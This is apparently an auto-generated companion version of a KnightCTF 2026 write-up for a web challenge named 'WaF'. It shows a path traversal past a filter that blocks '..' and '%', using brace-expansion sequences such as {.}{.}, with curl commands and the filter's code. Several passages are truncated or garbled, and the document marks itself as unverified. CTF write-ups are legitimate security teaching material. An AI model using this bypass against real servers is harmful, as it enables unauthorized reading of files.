# WaF - Web Challenge Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58BA9E2AD3342FF5`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: KnightCTF 2026/writeups/WEB_WaF.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/WEB_WaF.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** KnightCTF 2026
**Difficulty:** 

## Description

You can't get the /flag.txt ever. Link: http://{target_ip}:7789/ Hint from Discord: Author: "no need for any parameters"

## Concept

You can't get the /flag.txt ever. Link: http://{target_ip}:7789/ Hint from Discord: Author: "no need for any parameters"

## Objective

Reproduce the documented solution for WaF - Web Challenge Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Accessing the Web Application
- Testing Basic Paths
- WAF Bypass Research
- Path Traversal Without ".."

## Tools

curl, python, strings, file

## Phases

### analysis: Accessing the Web Application

When we visit the main page, we see a simple HTML form:

Documented artifact:

  
  Bee

  Input your name:
  
    
    Submit

### analysis: Testing Basic Paths

Perform the documented Testing Basic Paths step.

```bash
# Direct flag access
curl http://{target_ip}:7789/flag.txt
# Returns: Something wrong!!

# Known working endpoints
curl http://{target_ip}:7789/index.html  # Works
curl http://{target_ip}:7789/hello.html  # Works
```

### exploitation: WAF Bypass Research

The challenge title "WaF" suggests we need to bypass a Web Application Firewall. The HTML comment reveals: This means: Path traversal with .. is blocked URL encoding with % is blocked The filter checks the literal strings ".." and "%"

```python
if ".." in filename or "%" in filename:
    return "No no not like that :("
```

**Expected:** reveals: This means: Path traversal with .

### analysis: Path Traversal Without ".."

To reach the root directory and access flag.txt, we can use: This expands to: But crucially, the WAF only sees {.}{.} which doesn't match its filter!

Documented artifact:
/{.}{.}/{.}{.}/flag.txt

### analysis: Path Traversal Without ".." (command 2)

To reach the root directory and access flag.txt, we can use: This expands to: But crucially, the WAF only sees {.}{.} which doesn't match its filter!

```bash
/../../flag.txt
```

### analysis: Final Payload

Perform the documented Final Payload step.

```bash
curl http://{target_ip}:7789/{.}{.}/{.}{.}/flag.txt
```

### analysis: Response

Perform the documented Response step.

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- Read Error Messages Carefully: The HTML comment was a huge hint 2.
- Listen to Hints: "no need for any parameters" was the key insight 3.
- WAF Bypass Creativity: Sometimes the bypass is about character expansion/interpretation 4.
- Order of Operations: Understanding when filters apply vs when expansion happens 5.
- Glob Patterns: {.} expansion is a lesser-known technique for bypassing string-based filters

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `KnightCTF 2026/writeups/WEB_WaF.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/WEB_WaF.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
